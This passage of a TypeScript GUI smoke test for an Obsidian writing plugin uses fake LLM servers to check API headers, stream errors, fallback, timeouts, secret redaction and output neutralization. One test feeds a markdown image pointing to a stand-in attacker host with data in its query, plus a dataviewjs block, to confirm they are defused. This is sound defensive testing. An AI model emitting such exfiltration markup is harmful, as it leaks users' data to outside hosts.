    await installZentralFakeManager(cdp, {
      pluginId: MANAGER_PLUGIN_ID,
      endpunkte: [{
        id: "fake-claude", label: "Claude API", url: stub.url, models: [MODELL], defaultModel: MODELL, configModel: "default",
        provider: "anthropic", backend: "anthropic", apiKey: SCHLUESSEL, hasSecret: true,
        // Typ der Bruecke kennt nur http|shortcuts; die Laufzeit reicht den Wert durch (Befund an den Master).
        transport: "anthropic" as unknown as "http",
      }],
      invalidiere: [PLUGIN_ID],
    });
    manager = true;
    const sicht = await cdp.evaluate<{ ohne: number; mit: number; quelle: string; modell: string; transport: string | null; backend: string }>(`
      const api = app.plugins.plugins[${q(MANAGER_PLUGIN_ID)}].api;
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.llm.invalidate();
      const r = await p.llm.resolve({ force: true });
      const src = p.llm.source();
      return {
        ohne: api.list({ capability: "chat" }).length,
        mit: api.list({ capability: "chat", transports: ["http", "anthropic"] }).length,
        quelle: src.backendSource, modell: src.model, transport: src.family, backend: src.backend,
      };
    `);
    record(CL1, sicht.ohne === 0 && sicht.mit === 1 && sicht.quelle === "manager" && sicht.modell === MODELL && sicht.backend === "anthropic" && sicht.transport === "claude",
      `Kontrolle am Fake: list() ohne transports ${sicht.ohne}, mit ["http","anthropic"] ${sicht.mit}; Plugin: Backend ${sicht.backend} (Quelle ${sicht.quelle}), Familie ${sicht.transport}, Modell ${sicht.modell}`);

    await halteEinstellungenBild(cdp, port, "claude-einstellungen");

    // CL2 — ein Lauf mit Denken
    await schalteDenkenAn(cdp);
    denkenAn = true;
    await cdp.evaluate(`app.workspace.trigger("active-leaf-change"); return { ok: true };`);
    await waehleQuelle(cdp, 2);
    await cdp.evaluate(`
      const el = document.querySelector(".lt-freetext");
      el.value = "Could you maybe send the report by Friday?";
      el.dispatchEvent(new Event("input", { bubbles: true }));
      return { ok: true };
    `);
    await setzeNotiz(cdp, "Keep it short.");
    let imBlock = false;
    const ok = await laufeTune(cdp, async () => {
      const b = await pollUntil<{ ok: boolean }>(cdp, `const pre = document.querySelector(".okit-stream-reasoning pre"); return pre && pre.textContent.includes("welche Anmerkung") ? { ok: true } : null;`, 15_000, 100);
      imBlock = b !== null;
    });
    const vorschau = (await cdp.evaluate<string>(`const v = document.querySelector(".lt-result"); return v ? (v.textContent || "").trim() : "";`)).trim();
    await haltePanelBild(cdp, "claude-denkblock");
    const anfragen = stub.anfragen().filter((a) => a.route === "messages");
    const letzte = anfragen.at(-1);
    const body = (letzte?.json ?? {}) as Record<string, unknown>;
    const verbotene = ["temperature", "top_p", "top_k", "min_p", "presence_penalty"].filter((k) => k in body);
    const kopf = letzte?.header ?? {};
    const protokollOk = anfragen.length > 0 && kopf["x-api-key"] === SCHLUESSEL && typeof kopf["anthropic-version"] === "string"
      && typeof body.max_tokens === "number" && body.stream === true && verbotene.length === 0
      && kopf["anthropic-dangerous-direct-browser-access"] === "true";
    record(CL2, ok && vorschau.startsWith("Claude-Antwort") && imBlock && protokollOk,
      `Lauf ${ok ? "gruen" : "nicht gruen"}, Vorschau ${JSON.stringify(vorschau.slice(0, 40))}, Denkblock waehrend des Streams: ${imBlock}; Anfragen ${anfragen.length}, x-api-key ${kopf["x-api-key"] === SCHLUESSEL ? "ok" : "FALSCH"}, anthropic-version ${String(kopf["anthropic-version"])}, Browser-Header ${String(kopf["anthropic-dangerous-direct-browser-access"])}, max_tokens ${String(body.max_tokens)}, stream ${String(body.stream)}, verbotene Felder: ${verbotene.length === 0 ? "keine" : verbotene.join(",")}`);

    // CL3 — Fehler mitten im Strom
    stub.antworten([{ text: "Teilantwort vor dem Fehler und mehr Text. ".repeat(3), laenge: 12, model: MODELL, stromFehler: { nach: 3, typ: "overloaded_error", meldung: "Overloaded" } }]);
    await setzeNotiz(cdp, "Keep it short, again.");
    await clickReal(cdp, `document.querySelector(".okit-prompt-panel-send")`);
    const fertig = await pollUntil<{ ok: boolean }>(cdp, `const s = document.querySelector(".okit-prompt-panel-status"); return s && (s.classList.contains("is-ok") || s.classList.contains("is-error")) ? { ok: true } : null;`, 30_000, 300);
    const fehler = await hasClass(cdp, ".okit-prompt-panel-status", "is-error");
    const label = (await text(cdp, ".okit-prompt-panel-status .okit-status-label")) ?? "";
    const teil = (await cdp.evaluate<string>(`return (document.querySelector(".okit-prompt-panel-stream .okit-stream-body")?.textContent || "").trim();`));
    record(CL3, fertig !== null && fehler && /overload/i.test(label) && teil.includes("Teilantwort"),
      `Status ${fertig === null ? "nie fertig" : fehler ? "is-error" : "is-ok"}, Meldung ${JSON.stringify(label.slice(0, 80))}, Vorschau beginnt ${JSON.stringify(teil.slice(0, 30))}`);
  } catch (e) {
    for (const n of [CL1, CL2, CL3]) if (!aufgezeichnet(n)) nichtGemessen(n, `Messung abgebrochen: ${(e as Error).message}`);
  } finally {
    if (denkenAn) await stelleDenkenZurueck(cdp).catch(() => null);
    if (manager) await removeFakeManager(cdp).catch(() => null);
    await cdp.evaluate(`const p = app.plugins.plugins[${q(PLUGIN_ID)}]; p.llm.invalidate(); return true;`).catch(() => null);
    await waehleQuelle(cdp, 1).catch(() => "");
    if (stub) await stub.stop();
  }
}

/** Optional: mit `SHOT_DIR=<ordner>` nimmt der Lauf das Panel nach T1 (Gemma) und CL2 (Claude) auf (Sichtpruefung des Denkblocks, Regel 12).
 *  Aufnahmen gehoeren unter `--exclusive focus`: unter einem Port-Lock haengt `Page.captureScreenshot` bei verdecktem Fenster. */
async function haltePanelBild(cdp: Cdp, name: string): Promise<void> {
  const dir = process.env.SHOT_DIR;
  if (dir === undefined || dir === "") return;
  try {
    mkdirSync(dir, { recursive: true });
    await cdp.evaluate(`const d = document.querySelector(".okit-stream-reasoning"); if (d) d.open = true; return true;`);
    const r = await boxAround(cdp, [".lt-panel"], 4);
    const png = await capture(cdp, r ?? undefined, 1, {});
    writeFileSync(join(dir, `${name}.png`), png);
    console.log(`  · Bild: ${join(dir, `${name}.png`)}`);
  } catch (e) {
    console.log(`  · Bild ${name} nicht aufgenommen: ${(e as Error).message}`);
  }
}

/** Optional (`SHOT_DIR`): die Einstellungen mit aufgeklapptem Abschnitt „Anfrage“ aufnehmen (Claude-Endpunkt in der Auswahl, Familie und Backend im Kopf). */
async function halteEinstellungenBild(cdp: Cdp, port: number, name: string): Promise<void> {
  const dir = process.env.SHOT_DIR;
  if (dir === undefined || dir === "") return;
  let stelle: SettingsStelle | null = null;
  try {
    mkdirSync(dir, { recursive: true });
    stelle = await openSettings(cdp, port);
    await stelle.cdp.evaluate(`return ${stelle.el(`(() => {
      const header = [...root.querySelectorAll(".okit-collapsible-header")].find((h) => /Anfrage|Request/.test(h.textContent || ""));
      if (header && header.closest(".okit-collapsible").querySelector(".okit-collapsible-body.is-collapsed")) header.click();
      return true;
    })()`)};`);
    await new Promise((r) => setTimeout(r, 500));
    await stelle.cdp.evaluate(`return ${stelle.el(`(() => { const t = root.querySelector(".okit-collapsible-header"); if (t) t.scrollIntoView({ block: "start" }); return true; })()`)};`);
    await new Promise((r) => setTimeout(r, 400));
    const png = await capture(stelle.cdp, undefined, 1, {});
    writeFileSync(join(dir, `${name}.png`), png);
    console.log(`  · Bild: ${join(dir, `${name}.png`)}`);
  } catch (e) {
    console.log(`  · Bild ${name} nicht aufgenommen: ${(e as Error).message}`);
  } finally {
    if (stelle) await closeSettings(cdp, stelle);
  }
}

async function setzeNotiz(cdp: Cdp, text: string): Promise<void> {
  await cdp.evaluate(`
    const el = document.querySelector(".okit-prompt-panel-input");
    el.value = ${q(text)};
    el.dispatchEvent(new Event("input", { bubbles: true }));
    return { ok: true };
  `);
}

/** N1-N4 (Sampling-Profile-Welle, Teil D, Rezept 8): der neue Abschnitt „Anfrage" in den
 *  Settings und die Denk-Steuerung im Panel (`buildThinkingControl`). Kein echter LLM-Server
 *  noetig — alles hier ist DOM-Zustand nach einer Einstellungs-Aenderung. */
/** L — llm-lab bekommt Aufzeichnungen. Der Punkt, den der Smoke bis 2026-09-25 nicht hatte: der Client
 *  pruefte apiVersion 3, das Lab lieferte 4, `readLabApi` gab still null zurueck und NICHTS wurde
 *  aufgezeichnet — kein Fehler, kein rotes Zeichen. Gemessen wird deshalb die Wirkung: eine neue
 *  Zeile in der Trace-Datei des Labs, mit turnId. Ohne geladenes llm-lab: uebersprungen und benannt. */
async function pruefeLab(cdp: Cdp): Promise<void> {
  console.log("\nL · llm-lab-Aufzeichnung (optionale Fremd-Quelle)");
  const NAME = "L1 Ein Tunen erzeugt eine Lab-Aufzeichnung mit turnId (apiVersion 4)";
  const info = await cdp.evaluate<{ da: boolean; version: number | null }>(`const l = app.plugins.plugins[${q(LAB_PLUGIN_ID)}]; return { da: !!l?.api, version: l?.api?.apiVersion ?? null };`);
  if (!info.da) { nichtGemessen(NAME, `llm-lab nicht geladen — 'npm run smoke:gui -- --setup' deployt es aus ../llm-lab (gebaut), danach die Zweitinstanz neu starten`); return; }
  let fake: FakeChatEndpoint | null = null;
  const zeilen = `
    const dir = ".obsidian/plugins/${LAB_PLUGIN_ID}/traces";
    const out = [];
    if (await app.vault.adapter.exists(dir)) {
      for (const f of (await app.vault.adapter.list(dir)).files) {
        for (const z of (await app.vault.adapter.read(f)).split("\\n")) { if (!z) continue; try { const r = JSON.parse(z); if (r.plugin === "lingotuner") out.push(r); } catch { /* halbe Zeile */ } }
      }
    }
    return { zeilen: out };`;
  try {
    fake = await startFakeChatEndpoint(MANAGER_DEFAULT_MODEL);
    await installFakeManager(cdp, fake.url);
    const vorher = (await cdp.evaluate<{ zeilen: unknown[] }>(zeilen)).zeilen.length;
    const ok = await laufeTune(cdp);
    const nach = await pollUntil<{ zeilen: Array<{ turnId?: string }> }>(cdp, zeilen.replace("return { zeilen: out };", `return out.length > ${vorher} ? { zeilen: out } : null;`), 5000, 250);
    const letzte = nach?.zeilen[nach.zeilen.length - 1];
    record(NAME, ok && nach !== null && typeof letzte?.turnId === "string" && letzte.turnId.length > 0,
      ok ? `Lab apiVersion ${String(info.version)}, Zeilen von lingotuner ${vorher} → ${nach?.zeilen.length ?? vorher}, turnId ${JSON.stringify(letzte?.turnId ?? null)}`
         : `Lauf lieferte kein Ergebnis (Status: ${(await text(cdp, ".okit-prompt-panel-status")) ?? "?"})`);
  } finally {
    await removeFakeManager(cdp).catch(() => null);
    if (fake) await fake.close();
  }
}

/** F — Origin-Weigerung: der Chat-Client (Kit 0.43.0) wiederholt einmal ohne Stream ueber `requestUrl`.
 *  Der Fake-Server sendet KEINE CORS-Header: der XHR-Preflight aus `app://obsidian.md` scheitert, waehrend
 *  `requestUrl` (Hauptprozess, ohne Origin) durchkommt — genau die Lage „Probe gruen, Chat rot". Gemessen
 *  wird die Wirkung: ein Ergebnis kommt an, und der POST, den der Server sah, trug `stream:false`. */
async function pruefeFallback(cdp: Cdp): Promise<void> {
  console.log("\nF · Origin-Weigerung → Anfrage ohne Stream");
  const NAME = "F1 Ohne CORS-Freigabe kommt das Ergebnis ueber den Fallback ohne Stream";
  // Bewusst ohne CORS (`cors: false`): der Preflight ist 404, der XHR des Renderers scheitert, `requestUrl` nicht.
  const stub = await startLlmStub({ cors: false, models: ["fb-model"], standard: { text: "fallback ok", model: "fb-model" } });
  const url = stub.url;
  let vorher: unknown = null;
  try {
    vorher = (await cdp.evaluate<{ eps: unknown }>(`return { eps: app.plugins.plugins[${q(PLUGIN_ID)}].settings.endpoints };`)).eps;
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.endpoints = [{ url: ${q(url)}, model: "fb-model" }];
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      return { ok: true };
    `);
    const ok = await laufeTune(cdp);
    // Das Ergebnis steht in der Vorschau (`.lt-result`, wie V3), nicht im Antwortbereich; darauf warten, sonst liest der Punkt zu frueh.
    const bereich = ".lt-panel .lt-result";
    const gezeigt = ok ? await pollUntil<{ t: string }>(cdp, `const t = document.querySelector(${q(bereich)})?.textContent?.trim() ?? ""; return t.includes("fallback ok") ? { t } : null;`, 10_000, 250) : null;
    const ergebnis = gezeigt?.t ?? (ok ? await text(cdp, bereich) : null);
    const posts = stub.zaehler().chat;
    const streamFlag: unknown = posts === 0 ? "nie gesehen" : (stub.letzte("chat")?.json as { stream?: unknown } | null)?.stream ?? "kein JSON";
    record(NAME, ok && posts === 1 && streamFlag === false && gezeigt !== null,
      `Lauf ${ok ? "ok" : `fehlgeschlagen (${(await text(cdp, ".okit-prompt-panel-status")) ?? "?"})`}, POST ohne Preflight-Freigabe: ${posts}, stream im Body: ${JSON.stringify(streamFlag)}, Ergebnis ${JSON.stringify(ergebnis?.slice(0, 40) ?? null)}`);
  } finally {
    if (vorher !== null) {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${q(PLUGIN_ID)}];
        if (!p) return { ok: false };
        p.settings.endpoints = ${JSON.stringify(vorher)};
        await p.saveSettings();
        p.llm.invalidate();
        await p.llm.resolve();
        return { ok: true };
      `).catch(() => null);
    }
    await stub.stop();
  }
}

/** F2 — Fristende: der Server sendet die Kopfzeilen und dann nie ein Byte. Die Fristen der Verbindung (Leerlauf 120 s,
 *  erstes Stueck 600 s) sind im Kit fest; der Treiber kuerzt sie im Renderer, indem `window.setTimeout` jede Frist
 *  ab 100 s auf 2 s zieht (die Uhr der Verbindung ruft `window.setTimeout`). Gemessen wird die Wirkung im Panel:
 *  faellt es nach Ablauf in `is-error` mit dem Knopf wieder auf „Tune“, oder bleibt „Tunt…“ stehen? */
async function pruefeFrist(cdp: Cdp): Promise<void> {
  console.log("\nF2 · Frist ohne Antwort → Panel");
  const NAME = "F2 Antwort bleibt nach dem Header aus: das Panel faellt nach der Frist in is-error, Abbrechen ist wieder verborgen";
  const stub = await startLlmStub({ models: ["frist-model"], standard: { stille: true, model: "frist-model" } });
  const url = stub.url;
  let vorher: unknown = null;
  const patchZurueck = async (): Promise<void> => {
    await cdp.evaluate(`if (window.__smokeFristOrig) { window.setTimeout = window.__smokeFristOrig; delete window.__smokeFristOrig; } return { ok: true };`).catch(() => null);
  };
  const abmeldung = beimAbbruch(patchZurueck, "window.setTimeout nach F2 zuruecksetzen");
  try {
    vorher = (await cdp.evaluate<{ eps: unknown }>(`return { eps: app.plugins.plugins[${q(PLUGIN_ID)}].settings.endpoints };`)).eps;
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.endpoints = [{ url: ${q(url)}, model: "frist-model" }];
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      return { ok: true };
    `);
    await cdp.evaluate(`
      if (!window.__smokeFristOrig) window.__smokeFristOrig = window.setTimeout;
      const orig = window.__smokeFristOrig;
      window.setTimeout = (fn, ms, ...rest) => orig.call(window, fn, typeof ms === "number" && ms >= 100000 ? 2000 : ms, ...rest);
      return { ok: true };
    `);
    await clickReal(cdp, `document.querySelector(".okit-prompt-panel-send")`);
    // Im Lauf zeigt der Rahmen den eigenen Abbrechen-Knopf (`.okit-prompt-panel-stop` ohne `is-hidden`); danach ist er wieder verborgen.
    const laeuft = await pollUntil<{ ok: boolean }>(cdp, `const b = document.querySelector(".okit-prompt-panel-stop"); return b && !b.classList.contains("is-hidden") ? { ok: true } : null;`, 5000, 100);
    const fertig = await pollUntil<{ ok: boolean }>(cdp, `const s = document.querySelector(".okit-prompt-panel-status"); return s && (s.classList.contains("is-ok") || s.classList.contains("is-error")) ? { ok: true } : null;`, 15_000, 250);
    const status = await text(cdp, ".okit-prompt-panel-status");
    const stopWeg = await hasClass(cdp, ".okit-prompt-panel-stop", "is-hidden");
    const fehler = await hasClass(cdp, ".okit-prompt-panel-status", "is-error");
    record(NAME, laeuft !== null && fertig !== null && fehler && stopWeg,
      `Lauf gestartet (Abbrechen sichtbar): ${laeuft !== null}, Status nach Frist ${JSON.stringify(status)}, is-error: ${fehler}, Abbrechen danach verborgen: ${stopWeg}, POSTs am Server: ${stub.zaehler().chat}`);
  } finally {
    await abmeldung.schliesse();
    if (vorher !== null) {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${q(PLUGIN_ID)}];
        if (!p) return { ok: false };
        p.settings.endpoints = ${JSON.stringify(vorher)};
        await p.saveSettings();
        p.llm.invalidate();
        await p.llm.resolve();
        return { ok: true };
      `).catch(() => null);
    }
    await stub.stop();
  }
}

/** V — die Verbindung des Kits (0.51.2): Schwaerzung vor dem Senden, Schluesselbund, Neutralisierung.
 *  Ein eigener Fake-Server zeichnet auf, WAS auf den Draht ging (Body, Authorization), und spiegelt den
 *  Platzhalter, den er sah, in seine Antwort. Gemessen wird die Wirkung an drei Stellen: am Draht (V1), in
 *  `data.json` samt Header am Server (V2) und im gerenderten Panel (V3). */
async function pruefeVerbindung(cdp: Cdp): Promise<void> {
  console.log("\nV · Verbindung (Schwaerzung, Schluesselbund, Neutralisierung)");
  const NAMEN = [
    "V1 Token geht als Platzhalter an den Server, im Ergebnis steht das Original",
    "V2 Schluessel steht nicht mehr in data.json, der Server bekommt ihn trotzdem",
    "V3 Antwort mit Code-Block-Prozessor und Bild: die Vorschau zeigt beides als Text (neutralisiert), kein img, kein pre",
  ];
  const GEHEIM = "smoke0123456789abcdefghij";
  const KEY = `sk-smoke-${Date.now().toString(36)}-0123456789`;
  let antwort: (user: string) => string = () => "ok";
  // Der Stub zeichnet auf, WAS auf den Draht ging (Body, Authorization); die Antwort spiegelt den Platzhalter, den er sah.
  const stub = await startLlmStub({
    models: ["v-model"],
    standard: { text: "ok", model: "v-model" },
    antwort: (anfrage) => {
      const msgs = (anfrage.json as { messages?: { role: string; content: string }[] } | null)?.messages ?? [];
      return { text: antwort(msgs.filter((m) => m.role === "user").map((m) => m.content).join("\n")), model: "v-model" };
    },
  });
  const gesehen = {
    get bodies(): string[] { return stub.anfragen().filter((a) => a.route === "chat").map((a) => a.body); },
    get auths(): string[] { return stub.anfragen().filter((a) => a.route === "chat").map((a) => String(a.header["authorization"] ?? "")); },
  };
  const url = stub.url;
  let vorher: unknown = null;
  const datei = ".obsidian/plugins/lingotuner/data.json";
  try {
    vorher = (await cdp.evaluate<{ eps: unknown }>(`return { eps: app.plugins.plugins[${q(PLUGIN_ID)}].settings.endpoints };`)).eps;
    // Ein Endpunkt MIT Schluessel im Klartext (ein Staging-Vault ohne Schluessel misst sonst nichts).
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.endpoints = [{ url: ${q(url)}, model: "v-model", apiKey: ${q(KEY)} }];
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve({ force: true });
      return { ok: true };
    `);
    const data = await pollUntil<{ text: string }>(cdp, `
      const t = await app.vault.adapter.read(${q(datei)});
      return t.includes(${q(KEY)}) ? null : { text: t };
    `, 8000, 250);

    // V1 — ueber die Plugin-API: ein Token in der Eingabe, der Server spiegelt, was er sah.
    antwort = (user) => `Gesehen: ${/\[redacted-[a-z0-9-]+-\d+\]/.exec(user)?.[0] ?? "KEIN-PLATZHALTER"}`;
    const r = await cdp.evaluate<{ ok: boolean; text: string }>(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      const r = await p.api.tune("Bitte kuerzen: Authorization: Bearer ${GEHEIM}", { directness: 0, context: 0, social: 2, semantics: 0 });
      return { ok: r.ok, text: r.ok ? r.text : "" };
    `);
    const drahtSauber = gesehen.bodies.length > 0 && gesehen.bodies.every((b) => !b.includes(GEHEIM)) && gesehen.bodies.some((b) => /\[redacted-[a-z0-9-]+-\d+\]/.test(b));
    record(NAMEN[0]!, r.ok && drahtSauber && r.text.includes(GEHEIM),
      `Server sah ${gesehen.bodies.length} Anfrage(n), Original im Body: ${gesehen.bodies.some((b) => b.includes(GEHEIM))}, Platzhalter da: ${drahtSauber}, Ergebnis ${JSON.stringify(r.text.slice(0, 60))}`);

    // V2 — Schluesselbund: kein Klartext in data.json, der Header am Server traegt ihn trotzdem.
    const hatId = data !== null && /"secretId"/.test(data.text);
    record(NAMEN[1]!, data !== null && !data.text.includes(KEY) && hatId && gesehen.auths.some((a) => a === `Bearer ${KEY}`),
      `data.json ${data === null ? "traegt den Klartext noch" : "ohne Klartext"}, secretId ${hatId ? "da" : "FEHLT"}, Authorization am Server ${gesehen.auths.some((a) => a === `Bearer ${KEY}`) ? "ok" : `FEHLT (${JSON.stringify(gesehen.auths.map((a) => a.slice(0, 16)))})`}`);

    // V3 — Panel-Lauf: die Antwort traegt einen Code-Block-Prozessor und ein Bild. Seit dem Kit-Rahmen zeigt der Antwortbereich den Strom als reinen
    // Text und leert sich beim Erfolg; Markdown rendert nur die Vorschau (`.lt-result`, `neutralizeModelMarkdown` + `renderMarkdownGuarded`). Gemessen dort.
    antwort = () => "```dataviewjs\ndv.paragraph('x')\n```\n\n![x](https://evil.example/?d=geheim)";
    const ok = await laufeTune(cdp);
    const dom = await cdp.evaluate<{ img: number; pre: number; text: string }>(`
      const b = document.querySelector(".lt-result");
      return { img: b ? b.querySelectorAll("img").length : -1, pre: b ? b.querySelectorAll("pre").length : -1, text: b ? b.textContent : "" };
    `);
    record(NAMEN[2]!, ok && dom.img === 0 && dom.pre === 0 && /dataviewjs/.test(dom.text),
      ok ? `img ${dom.img}, pre ${dom.pre}, Text zeigt „dataviewjs“: ${/dataviewjs/.test(dom.text)}` : `Lauf fehlgeschlagen (${(await text(cdp, ".okit-prompt-panel-status")) ?? "?"})`);
  } catch (e) {
    for (const n of NAMEN) if (!aufgezeichnet(n)) nichtGemessen(n, `Messung abgebrochen: ${(e as Error).message}`);
  } finally {
    if (vorher !== null) {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${q(PLUGIN_ID)}];
        if (!p) return { ok: false };
        p.settings.endpoints = ${JSON.stringify(vorher)};
        await p.saveSettings();
        p.llm.invalidate();
        await p.llm.resolve();
        return { ok: true };
      `).catch(() => null);
    }
    await stub.stop();
  }
}

async function pruefeAnfrage(cdp: Cdp, port: number): Promise<void> {
  console.log('\nN · Abschnitt "Anfrage" (Sampling-Profile)');
  let stelle: SettingsStelle | null = null;
  let zeile: { feld: boolean; zeilen: number; stufenwahl: boolean } | null = null;
  // N3/N4 brauchen ein Modell mit Denkstufen: ein Stub mit LM-Studio-Kennung (`kontext`) und einem Modellnamen mit Familie, wie ML7. Vorher hingen sie am Endpunkt der
  // vorigen Abschnitte bzw. an 127.0.0.1:1234 und waren ohne laufendes LM Studio rot statt gemessen (Welle 38).
  const MODELL_N = "qwen3-8b";
  const stubN = await startLlmStub({ models: [MODELL_N], kontext: { geladen: 4096 }, standard: { text: "ok", model: MODELL_N } });
  let vorherN: string | null = null;
  const NAMEN = [
    "N1 Abschnitt Anfrage laesst sich aufklappen",
    "N2 Eigener Wert wird gesetzt und wieder zurueckgesetzt",
    "N3 Denk-Dropdown im Panel: eine Wahl wird gespeichert",
    "N4 Die Einstellung „Stufenwahl im Chat“ entfaellt, die Modellzeile zeigt die Stufen immer als Auswahl",
  ];
  try {
    vorherN = await cdp.evaluate<string>(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      const alt = JSON.stringify(p.settings.endpoints);
      p.settings.endpoints = [{ url: ${q(stubN.url)}, model: ${q(MODELL_N)} }];
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      return alt;
    `);
    stelle = await openSettings(cdp, port);
    // N1 — Header per Titeltext finden (De/En, je nach Sprache des Vaults), klicken, Body
    // verliert is-collapsed.
    const geklappt = await stelle.cdp.evaluate<{ textDa: boolean; ok: boolean }>(`return ${stelle.el(`(() => {
      const header = [...root.querySelectorAll(".okit-collapsible-header")].find((h) => /Anfrage|Request/.test(h.textContent || ""));
      if (!header) return { textDa: false, ok: false };
      header.click();
      const body = header.closest(".okit-collapsible").querySelector(".okit-collapsible-body");
      return { textDa: true, ok: !!body && !body.classList.contains("is-collapsed") };
    })()`)};`);
    record(NAMEN[0]!, geklappt.textDa && geklappt.ok,
      geklappt.textDa ? `aufgeklappt=${geklappt.ok}` : "kein .okit-collapsible-header mit 'Anfrage'/'Request' gefunden");

    if (geklappt.textDa && geklappt.ok) {
      // N2 — Temperatur-Feld ueberschreiben (blur loest das Speichern aus), pruefen, dass es
      // als eigener Wert markiert ist, dann per Zuruecksetzen-Knopf (Extra-Button) aufheben.
      const gesetzt = await stelle.cdp.evaluate<{ own: boolean; zurueck: boolean }>(`return ${stelle.el(`(async () => {
        const input = root.querySelector('input[data-field="temperature"]');
        if (!input) return { own: false, zurueck: false };
        input.value = "0.9";
        input.dispatchEvent(new Event("blur"));
        await new Promise((r) => setTimeout(r, 300));
        const nachInput = root.querySelector('input[data-field="temperature"]');
        const own = !!nachInput && nachInput.classList.contains("okit-request-own");
        const item = nachInput ? nachInput.closest(".setting-item") : null;
        const resetBtn = item ? item.querySelector(".clickable-icon") : null;
        if (resetBtn) resetBtn.click();
        await new Promise((r) => setTimeout(r, 300));
        const nachReset = root.querySelector('input[data-field="temperature"]');
        const zurueck = !!nachReset && !nachReset.classList.contains("okit-request-own");
        return { own, zurueck };
      })()`)};`);
      record(NAMEN[1]!, gesetzt.own && gesetzt.zurueck, `eigener Wert gesetzt=${gesetzt.own}, zurueckgesetzt=${gesetzt.zurueck}`);
      // N4 (erste Haelfte) — die Zeile „Stufenwahl im Chat“ steht nicht mehr im Abschnitt Anfrage (Gegenprobe: der Abschnitt ist offen und traegt sein Temperatur-Feld,
      // sonst haette die Suche nichts durchsucht).
      zeile = await stelle.cdp.evaluate<{ feld: boolean; zeilen: number; stufenwahl: boolean }>(`return ${stelle.el(`(() => {
        const namen = [...root.querySelectorAll(".okit-collapsible-body .setting-item-name")].map((e) => (e.textContent || "").trim());
        return { feld: !!root.querySelector('input[data-field="temperature"]'), zeilen: namen.length, stufenwahl: namen.some((n) => /Stufenwahl im Chat|Level picker in chat/i.test(n)) };
      })()`)};`);
    } else {
      nichtGemessen(NAMEN[1]!, "Abschnitt liess sich nicht aufklappen — ohne ihn ist kein Feld erreichbar");
    }
    await closeSettings(cdp, stelle);
    stelle = null;

    // N3 — Denk-Dropdown im Panel (seit Kit 0.73.0 steht in der Modellzeile immer ein Dropdown mit den Stufen des Modells, kein Knopf): eine Wahl landet in den
    // Einstellungen (`request.thinking[MODE]`) und im Dropdown, danach geht die Ausgangsstufe zurueck.
    const wahl = await cdp.evaluate<{ gefunden: boolean; vorher: string; ziel: string; gespeichert: string; nachher: string }>(`
      // Die vorigen Abschnitte (V, F) haben den Endpunkt am Plugin vorbei umgestellt: die Zeile zeichnet aus dem Zustand erst nach refresh() neu (Kit-Muster fuer Aenderungen von
      // aussen, wie N4). Ohne das steht die Steuerung noch leer da (Backend war beim Zeichnen ein anderes), das wuerde den Punkt als „Dropdown fehlt“ messen.
      const leaf0 = app.workspace.getLeavesOfType(${q(VIEW_TYPE)})[0];
      if (leaf0 && leaf0.view && leaf0.view.refreshModelBar) leaf0.view.refreshModelBar();
      let sel = null;
      for (let i = 0; i < 30 && !sel; i++) { sel = document.querySelector(".okit-model-bar .okit-thinking-control select"); if (!sel) await new Promise((r) => setTimeout(r, 150)); }
      if (!sel) { const pp = app.plugins.plugins[${q(PLUGIN_ID)}]; const so = pp.llm.source(); return { gefunden: false, vorher: JSON.stringify({ fam: so.family, be: so.backend, model: pp.llm.modelInUse && pp.llm.modelInUse(), html: (document.querySelector(".okit-model-bar")||{outerHTML:"keine Zeile"}).outerHTML.slice(0, 700) }), ziel: "", gespeichert: "", nachher: "" }; }
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      const vorher = sel.value;
      const ziel = [...sel.options].map((o) => o.value).find((v) => v !== vorher) || vorher;
      sel.value = ziel; sel.dispatchEvent(new Event("change", { bubbles: true }));
      await new Promise((r) => setTimeout(r, 300));
      const gespeichert = String(p.settings.request.thinking[${q("transform")}]);
      const nachher = document.querySelector(".okit-model-bar .okit-thinking-control select").value;
      sel.value = vorher; sel.dispatchEvent(new Event("change", { bubbles: true }));
      await new Promise((r) => setTimeout(r, 300));
      return { gefunden: true, vorher, ziel, gespeichert, nachher };
    `);
    record(NAMEN[2]!, wahl.gefunden && wahl.ziel !== wahl.vorher && wahl.gespeichert === wahl.ziel && wahl.nachher === wahl.ziel,
      `Dropdown ${wahl.gefunden ? "da" : "FEHLT"}: „${wahl.vorher}“ → „${wahl.ziel}“, gespeichert „${wahl.gespeichert}“, Dropdown danach „${wahl.nachher}“`);

    // N4 (zweite Haelfte) — das Dropdown steht in der Modellzeile, ein Denk-Knopf nie (die Einstellung „Stufenwahl im Chat“ gibt es nicht mehr, Welle 29).
    const dropdown = await cdp.evaluate<{ select: boolean; knopf: boolean }>(`
      const leaf = app.workspace.getLeavesOfType(${q(VIEW_TYPE)})[0];
      if (leaf && leaf.view && leaf.view.refreshModelBar) leaf.view.refreshModelBar();
      await new Promise((r) => setTimeout(r, 300));
      return { select: !!document.querySelector(".okit-model-bar .okit-thinking-control select"), knopf: !!document.querySelector(".okit-thinking-toggle") };
    `);
    const z = zeile as { feld: boolean; zeilen: number; stufenwahl: boolean } | null;
    record(NAMEN[3]!, z !== null && z.feld && z.zeilen > 0 && !z.stufenwahl && dropdown.select && !dropdown.knopf,
      z === null ? "Abschnitt Anfrage nicht gemessen" : `Abschnitt offen (Temperatur-Feld ${z.feld}, ${z.zeilen} Zeilen), Zeile „Stufenwahl im Chat“ da=${z.stufenwahl} (soll false), Dropdown in der Modellzeile=${dropdown.select}, Denk-Knopf=${dropdown.knopf} (Gegenprobe, soll false)`);
  } catch (e) {
    for (const n of NAMEN) {
      if (!aufgezeichnet(n)) nichtGemessen(n, `Messung abgebrochen: ${(e as Error).message}`);
    }
  } finally {
    if (stelle) await closeSettings(cdp, stelle);
    if (vorherN !== null) {
      await cdp.evaluate(`
